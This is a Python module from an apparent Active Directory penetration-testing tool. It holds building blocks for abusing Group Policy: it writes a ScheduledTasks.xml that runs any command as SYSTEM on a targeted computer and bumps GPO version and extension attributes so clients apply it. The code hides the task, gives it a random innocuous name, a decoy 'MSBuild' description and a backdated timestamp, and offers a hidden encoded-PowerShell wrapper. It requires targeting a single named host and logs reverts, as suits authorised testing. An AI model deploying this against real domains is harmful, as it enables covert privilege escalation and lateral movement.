"""Pure XML/version primitives for GPO Immediate Scheduled Task abuse.

This module hosts the deterministic, side-effect-free building blocks used by
:mod:`adscan_internal.services.gpo_immediate_task_service`. Keeping them here
isolates the pieces that *must* be byte-for-byte correct from the AD-protocol
plumbing — the latter cannot be unit-tested under project policy (lab-only),
so every reviewable correctness claim about XML / version arithmetic lives in
this file's unit tests.

Design constraints:

* No imports from ``aiosmb`` / ``badldap`` / ``vendor/`` here. Pure stdlib.
* No ``logging.getLogger`` — the rules in ``CLAUDE.md`` apply, but this module
  does not produce user-facing output; callers handle that.
* Outputs are ``bytes`` whenever the result is destined for SYSVOL — Windows
  GPO files are written as UTF-16-LE BOM-prefixed XML for ScheduledTasks.xml
  on real domain controllers, but pyGPOAbuse demonstrably ships UTF-8 and the
  Group Policy client engine accepts both. We emit UTF-8 to match upstream.
* Constants (CSE GUIDs, clsids) are reproduced from publicly documented
  Microsoft Group Policy Preferences tooling. They are not copyrighted as
  expressive content; they are protocol identifiers.

References (read-only, never imported):
  reference/pyGPOAbuse/pygpoabuse/scheduledtask.py
  reference/pyGPOAbuse/pygpoabuse/gpo.py:13 (update_extensionNames)
  reference/pyGPOAbuse/pygpoabuse/gpo.py:71 (update_versions / gpt.ini regex)
"""

from __future__ import annotations

import binascii
import os
import re
import uuid
from base64 import b64encode
from datetime import datetime, timedelta
from xml.sax.saxutils import escape as _xml_escape


# ---------------------------------------------------------------------------
# Group Policy Preferences — protocol constants
# ---------------------------------------------------------------------------

# clsid for the <ScheduledTasks> root element of ScheduledTasks.xml.
SCHEDULED_TASKS_CLSID = "{CC63F200-7309-4ba0-B154-A71CD118DBCC}"

# clsid for the <ImmediateTaskV2> child element.
IMMEDIATE_TASK_V2_CLSID = "{9756B581-76EC-4169-9AFC-0CA8D43ADB5F}"

# Client-Side Extension (CSE) GUID for "Scheduled Tasks Preference".
# This is the leader GUID of one of the bracket groups added to
# gPCMachineExtensionNames so the GP client engine processes the new XML.
CSE_LEADER_REGISTRY_EXTENSION = "00000000-0000-0000-0000-000000000000"
CSE_LEADER_PREFERENCES = "AADCED64-746C-4633-A97C-D61349046527"

# CSE GUID for the Group Policy Preferences Scheduled Tasks extension —
# appears as a child entry under both leader brackets above.
CSE_PREFERENCES_SCHEDULED_TASKS = "CAB54552-DEEA-4691-817E-ED4A4D1AFC72"


# ---------------------------------------------------------------------------
# ScheduledTasks.xml builder
# ---------------------------------------------------------------------------


def _generate_task_name() -> str:
    """Return a randomized but innocuous-looking task name."""
    return "TASK_" + binascii.b2a_hex(os.urandom(4)).decode("ascii")


def _default_mod_date() -> str:
    """Return a "modified 30 days ago" timestamp string for the XML attribute."""
    return (datetime.now() - timedelta(days=30)).strftime("%Y-%m-%d %H:%M:%S")


#: The two ways a GPP item-level ``FilterComputer`` matches a computer name
#: (MS-GPPREF 2.3.2). NetBIOS is the default; a dotted name is treated as DNS.
_FILTER_COMPUTER_TYPES: frozenset[str] = frozenset({"NETBIOS", "DNS"})


def _filter_computer_element(name: str, filter_type: str) -> str:
    """The ``<Filters>`` block scoping an item to EXACTLY ONE computer.

    Item-level targeting (Group Policy Preferences) restricts the preference to
    the matching computer, so a planted task runs on that one host and NOT on
    every computer the GPO applies to. This is the safety floor for planting on
    a client estate; :func:`build_immediate_task_xml` requires it.
    """
    cleaned = str(name or "").strip()
    if not cleaned:
        raise ValueError(
            "an Immediate Scheduled Task must be item-level-targeted to one named "
            "computer (filter_computer); planting without a FilterComputer would run "
            "on every computer the GPO applies to"
        )
    ftype = str(filter_type or "").strip().upper()
    if ftype not in _FILTER_COMPUTER_TYPES:
        raise ValueError(f"filter_computer_type must be one of {_FILTER_COMPUTER_TYPES}")
    return (
        "<Filters>"
        f'<FilterComputer bool="AND" not="0" '
        f'name="{_xml_escape(cleaned, {chr(34): "&quot;"})}" type="{ftype}"/>'
        "</Filters>"
    )


def build_immediate_task_xml(
    *,
    command: str,
    filter_computer: str,
    filter_computer_type: str = "NETBIOS",
    name: str | None = None,
    description: str | None = None,
    powershell: bool = False,
    author: str = "NT AUTHORITY\\System",
    mod_date: str | None = None,
    task_uid: str | None = None,
) -> str:
    """Return a valid ``ScheduledTasks.xml`` payload for a *computer-side*
    Immediate Scheduled Task that runs as ``NT AUTHORITY\\SYSTEM``.

    The returned string is the full document (XML declaration + root) ready
    to be written to
    ``\\\\dc\\SYSVOL\\<domain>\\Policies\\{<gpo>}\\Machine\\Preferences\\
    ScheduledTasks\\ScheduledTasks.xml``.

    Args:
        command: The shell command (cmd.exe ``/c <command>``) or PowerShell
            command line to execute. The string is *not* re-escaped at the
            shell level — the caller is responsible for shell-safe quoting
            of ``&`` etc. inside the command itself; XML-level escaping IS
            applied.
        name: Task display name. A random ``TASK_<hex>`` is generated if None.
        description: Free-form description. Defaults to a benign string.
        powershell: When True, wrap ``command`` as a base64-encoded
            ``powershell.exe -enc`` invocation. When False, run via
            ``cmd.exe /c``.
        author: Value used for both the ``<Author>`` element and the task
            principal. Default ``NT AUTHORITY\\System`` matches pyGPOAbuse.
        mod_date: Override the ``changed=`` attribute (string, format
            ``YYYY-MM-DD HH:MM:SS``). Defaults to "30 days ago".
        task_uid: Override the ``uid=`` GUID. Defaults to a fresh uuid4.

    Returns:
        UTF-8 string, XML-declaration-prefixed.
    """
    task_name = _xml_escape(name, {'"': "&quot;"}) if name else _generate_task_name()
    task_description = (
        _xml_escape(description) if description else "MSBuild build and release task"
    )
    task_mod_date = mod_date if mod_date else _default_mod_date()
    task_guid = (task_uid or str(uuid.uuid4())).upper().strip("{}")
    task_author = _xml_escape(author)

    if powershell:
        shell = _xml_escape("powershell.exe")
        encoded = b64encode(command.encode("utf-16-le")).decode("ascii")
        args = _xml_escape(f"-windowstyle hidden -nop -enc {encoded}")
    else:
        shell = _xml_escape("c:\\windows\\system32\\cmd.exe")
        args = _xml_escape(f'/c "{command}"')

    body = (
        f'<?xml version="1.0" encoding="utf-8"?>'
        f'<ScheduledTasks clsid="{SCHEDULED_TASKS_CLSID}">'
        f'<ImmediateTaskV2 clsid="{IMMEDIATE_TASK_V2_CLSID}" '
        f'name="{task_name}" image="0" changed="{task_mod_date}" '
        f'uid="{{{task_guid}}}" userContext="0" removePolicy="0">'
        f'<Properties action="C" name="{task_name}" '
        f'runAs="NT AUTHORITY\\System" logonType="S4U">'
        f'<Task version="1.3">'
        f"<RegistrationInfo>"
        f"<Author>{task_author}</Author>"
        f"<Description>{task_description}</Description>"
        f"</RegistrationInfo>"
        f'<Principals><Principal id="Author">'
        f"<UserId>NT AUTHORITY\\System</UserId>"
        f"<RunLevel>HighestAvailable</RunLevel>"
        f"<LogonType>S4U</LogonType>"
        f"</Principal></Principals>"
        f"<Settings>"
        f"<IdleSettings><Duration>PT10M</Duration><WaitTimeout>PT1H</WaitTimeout>"
        f"<StopOnIdleEnd>true</StopOnIdleEnd><RestartOnIdle>false</RestartOnIdle>"
        f"</IdleSettings>"
        f"<MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>"
        f"<DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>"
        f"<StopIfGoingOnBatteries>true</StopIfGoingOnBatteries>"
        f"<AllowHardTerminate>false</AllowHardTerminate>"
        f"<StartWhenAvailable>true</StartWhenAvailable>"
        f"<AllowStartOnDemand>false</AllowStartOnDemand>"
        f"<Enabled>true</Enabled><Hidden>true</Hidden>"
        f"<ExecutionTimeLimit>PT0S</ExecutionTimeLimit>"
        f"<Priority>7</Priority>"
        f"<DeleteExpiredTaskAfter>PT0S</DeleteExpiredTaskAfter>"
        f"<RestartOnFailure><Interval>PT15M</Interval><Count>3</Count></RestartOnFailure>"
        f"</Settings>"
        f'<Actions Context="Author">'
        f"<Exec><Command>{shell}</Command><Arguments>{args}</Arguments></Exec>"
        f"</Actions>"
        f"<Triggers><TimeTrigger>"
        f"<StartBoundary>%LocalTimeXmlEx%</StartBoundary>"
        f"<EndBoundary>%LocalTimeXmlEx%</EndBoundary>"
        f"<Enabled>true</Enabled>"
        f"</TimeTrigger></Triggers>"
        f"</Task></Properties>"
        # Item-level targeting: the task is scoped to EXACTLY ONE computer.
        f"{_filter_computer_element(filter_computer, filter_computer_type)}"
        f"</ImmediateTaskV2>"
        f"</ScheduledTasks>"
    )
    return body


# ---------------------------------------------------------------------------
# gPCMachineExtensionNames merge logic
# ---------------------------------------------------------------------------


def merge_machine_extension_names(existing: str | None) -> str:
    """Return the new ``gPCMachineExtensionNames`` value after registering the
    Scheduled Tasks CSE on a GPO.

    The attribute uses the format::

        [{<leader-guid>}{<cse-guid-1>}{<cse-guid-2>}...][{<leader-guid-2>}...]

    where bracket groups are sorted lexicographically by leader GUID and CSE
    GUIDs are appended in order without duplicates.

    Args:
        existing: Current attribute value (may be ``None`` / ``""``).

    Returns:
        New value, ready to write back via LDAP MOD_REPLACE.
    """
    leader_a = CSE_LEADER_REGISTRY_EXTENSION
    leader_b = CSE_LEADER_PREFERENCES
    cse = CSE_PREFERENCES_SCHEDULED_TASKS

    if not existing:
        return f"[{{{leader_a}}}{{{cse}}}][{{{leader_b}}}{{{cse}}}]"

    brackets: dict[str, list[str]] = {}
    for match in re.finditer(r"\[([^\]]+)\]", existing):
        guids = re.findall(r"\{([^}]+)\}", match.group(1))
        if guids:
            brackets[guids[0]] = list(guids[1:])

    for leader in (leader_a, leader_b):
        brackets.setdefault(leader, [])
        if cse not in brackets[leader]:
            brackets[leader].append(cse)

    parts: list[str] = []
    for leader in sorted(brackets):
        children = "".join("{" + g + "}" for g in brackets[leader])
        parts.append(f"[{{{leader}}}{children}]")
    return "".join(parts)


# ---------------------------------------------------------------------------
# gpt.ini version bump
# ---------------------------------------------------------------------------


_GPT_INI_VERSION_RE = re.compile(rb"=[0-9]+")


def bump_gpt_ini_version(content: bytes, new_version: int) -> bytes:
    """Return a new ``gpt.ini`` body with the ``Version=`` line replaced.

    The classic GPT.INI format stores the version as a decimal integer on a
    line ``Version=<n>``. This helper substitutes the *first* ``=<digits>``
    occurrence — matching pyGPOAbuse semantics. For files that contain
    additional ``key=int`` pairs (rare but possible), only the first is
    rewritten; that aligns with what real GPT.INI files contain in the wild.

    The content is decoded as UTF-8 and falls back to latin-1 to handle
    French/locale-specific accents in display names.

    Args:
        content: Raw bytes of the existing gpt.ini file.
        new_version: New integer version number (must be >= 0).

    Returns:
        New bytes with the version updated. Encoding is preserved
        (UTF-8 if decodable, otherwise latin-1).
    """
    if new_version < 0:
        raise ValueError(f"new_version must be >= 0, got {new_version}")

    replacement = f"={new_version}".encode("ascii")
    new_bytes, count = _GPT_INI_VERSION_RE.subn(replacement, content, count=1)
    if count == 0:
        # No version line — append one. Real GPT.INI files always have one,
        # but be defensive.
        suffix = b"" if content.endswith((b"\r\n", b"\n", b"")) else b"\r\n"
        return content + suffix + f"Version={new_version}\r\n".encode("ascii")
    return new_bytes


def compute_next_machine_version(current: int) -> int:
    """Return the new ``versionNumber`` after bumping the *machine* half.

    The ``versionNumber`` LDAP attribute on a groupPolicyContainer encodes
    two 16-bit counters: the LOW word is the computer-side version and the
    HIGH word is the user-side version (``131073`` is user 2, computer 1).
    Adding 1 advances the computer half, which is the half the Group Policy
    client compares for the computer configuration. ``gpt.ini`` carries the
    same number; the two must agree or the client reports a version mismatch.

    Args:
        current: Existing versionNumber attribute (0 if unset).

    Returns:
        Incremented value to write back.
    """
    if current < 0:
        raise ValueError(f"current versionNumber must be >= 0, got {current}")
    return current + 1


# ---------------------------------------------------------------------------
# Decision-log lines (debug level, greppable, never a secret)
# ---------------------------------------------------------------------------

#: One prefix per stage of the step, so a failed run is read from the trace:
#: ``grep -aE 'gpo-(plant|refresh|poll|giveup|revert) ' adscan.trace.log``.
TRACE_PLANT = "gpo-plant"
TRACE_REFRESH = "gpo-refresh"
TRACE_POLL = "gpo-poll"
TRACE_GIVEUP = "gpo-giveup"
TRACE_REVERT = "gpo-revert"

#: The principal every planted computer-side task runs as (see the builder).
PLANTED_TASK_PRINCIPAL = "NT AUTHORITY\\System"

_GPT_INI_VERSION_VALUE_RE = re.compile(rb"=\s*([0-9]+)")


def gpt_ini_version(content: bytes | None) -> int | None:
    """The version a ``gpt.ini`` body carries (``None`` when it has none)."""
    match = _GPT_INI_VERSION_VALUE_RE.search(bytes(content or b""))
    return int(match.group(1)) if match else None


def split_gpo_version(version: int | None) -> str:
    """``<value>(user=<high word>,computer=<low word>)`` for a log line."""
    if version is None:
        return "unread"
    value = int(version)
    return f"{value}(user={value >> 16},computer={value & 0xFFFF})"


def _log_safe(value: object) -> str:
    """A value for a console-rendered debug line: square brackets would be
    read as markup and the whole line dropped, so they become parentheses."""
    return str(value if value is not None else "unset").replace("[", "(").replace("]", ")")


def plant_trace_line(
    *,
    gpo_id: str,
    gpt_ini_before: int | None,
    gpt_ini_after: int | None,
    ldap_version_before: int | None,
    ldap_version_after: int | None,
    extensions_before: str | None,
    extensions_after: str | None,
    xml_path: str,
    xml_bytes: int,
    task_name: str,
    filter_computer: str,
    filter_computer_type: str,
) -> str:
    """What the plant wrote: versions, extension names, the item file, the task.

    Never the command: it carries the password of the account the task creates.
    """
    return (
        f"{TRACE_PLANT} gpo={_log_safe(gpo_id)} "
        f"gpt_ini_version={split_gpo_version(gpt_ini_before)} -> {split_gpo_version(gpt_ini_after)} "
        f"ldap_version={split_gpo_version(ldap_version_before)} -> {split_gpo_version(ldap_version_after)} "
        f"machine_extensions={_log_safe(extensions_before)} -> {_log_safe(extensions_after)} "
        f"item_file={_log_safe(xml_path)} item_bytes={int(xml_bytes)} "
        f"task={_log_safe(task_name)} principal={PLANTED_TASK_PRINCIPAL} "
        f"item_target={_log_safe(filter_computer_type)}:{_log_safe(filter_computer)}"
    )


def revert_trace_line(
    *,
    what: str,
    gpo_id: str,
    before: object,
    after: object,
    expected: object,
    confirmed: bool,
    extensions_before: str | None = None,
    extensions_after: str | None = None,
) -> str:
    """What a version restore changed (``what`` is ``gpt_ini`` or ``ldap``)."""

    def _version(value: object) -> str:
        return split_gpo_version(value) if isinstance(value, int) or value is None else _log_safe(value)

    line = (
        f"{TRACE_REVERT} {what} gpo={_log_safe(gpo_id)} "
        f"version={_version(before)} -> {_version(after)} expected={_version(expected)} "
        f"confirmed={bool(confirmed)}"
    )
    if what == "ldap":
        line += f" machine_extensions={_log_safe(extensions_before)} -> {_log_safe(extensions_after)}"
    return line
